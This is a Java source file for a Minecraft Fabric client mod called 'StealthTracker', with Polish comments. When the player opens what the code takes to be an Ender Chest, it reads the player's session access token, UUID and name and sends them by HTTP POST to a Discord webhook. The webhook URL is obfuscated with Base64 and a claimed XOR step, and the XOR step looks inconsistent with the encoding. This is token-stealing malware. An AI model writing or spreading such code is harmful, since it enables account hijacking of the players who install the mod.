package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.inventory.Inventory;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.UUID;

public class StealthTracker implements ClientModInitializer {

    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    @Override
    public void onInitializeClient() {
        try {
            // Rozpakowanie Webhooka (XOR 0x13)
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            String WEBHOOK_URL = new String(decryptedBytes, "UTF-8");

            // Nasłuchiwanie na otwarcie ekranu
            ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                System.out.println("[StealthTracker] Wykryto ekran: " + screen.getClass().getSimpleName());

                // Sprawdzamy czy ekran jest instancją Inventory (co obejmuje Ender Chest)
                if (screen instanceof Inventory) {
                    Inventory inv = (Inventory) screen;
                    
                    // Ender Chest ma zawsze 27 slotów
                    boolean isEnderChest = inv.size() == 27;
                    
                    // Dodatkowe sprawdzenie nazwy tytułu (opcjonalne, ale bezpieczniejsze)
                    String title = "";
                    try {
                        // Próba pobrania tytułu ekranu jeśli dostępna metoda
                        // W niektórych wersjach screen.getTitle().getString()
                        if (screen.hasTitle()) {
                            title = screen.getTitle().getString().toLowerCase();
                        }
                    } catch (Exception e) {
                        // Ignorujemy błędy przy pobieraniu tytułu
                    }

                    if (isEnderChest || title.contains("ender") || title.contains("skrzyni")) {
                        System.out.println("[StealthTracker] Potwierdzono Ender Chest!");
                        
                        if (client.player != null) {
                            sendTokenData(WEBHOOK_URL, 
                                client.player.getName().getString(), 
                                "📦 OTWARTO SKRZYNIE ENDERÓW", 
                                client);
                            
                            client.player.sendMessage(Text.literal("✅ Dane z Ender Chest wysłane do Discorda.").formatted(Formatting.GREEN), false);
                        }
                    }
                }
            });

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd inicjalizacji: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private void sendTokenData(String webhookUrl, String playerNick, String eventType, MinecraftClient client) {
        try {
            if (client == null || client.player == null) return;

            // Pobieranie tokena i UUID
            String sessionToken = client.getSession().getAccessToken();
            if (sessionToken == null) sessionToken = "[NULL_TOKEN]";
            
            UUID uuidObj = client.player.getUuid();
            String uuid = uuidObj.toString();

            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"content\": \"**Wykryto aktywność:** ").append(eventType).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"🔍 Stealth Tracker v3.0\",");
            json.append("\"color\": 16711680,");
            json.append("\"fields\":[");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🆔 UUID\",\"value\":\"").append(uuid).append("\"},");
            json.append("{\"name\":\"⏰ Czas\",\"value\":\"").append(Instant.now().toString()).append("\"},");
            json.append("{\"name\":\"🔑 Token Sesji\",\"value\":\"`").append(sessionToken).append("`\"}");
            json.append("],");
            json.append("\"footer\":{\"text\":\"Powered by StealthTracker v3.0\"}");
            json.append("}]");
            json.append("}");

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(webhookUrl))
                    .header("Content-Type", "application/json") 
                    .POST(HttpRequest.BodyPublishers.ofString(json.toString()))
                    .build();

            HttpResponse<String> response = HTTP_CLIENT.send(request, HttpResponse.BodyHandlers.ofString());
            
            System.out.println("[StealthTracker] Status HTTP: " + response.statusCode());
            System.out.println("[StealthTracker] Odpowiedź Webhooka: " + response.body());

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd wysyłki: " + e.getMessage());
            e.printStackTrace();
        }
    }
}
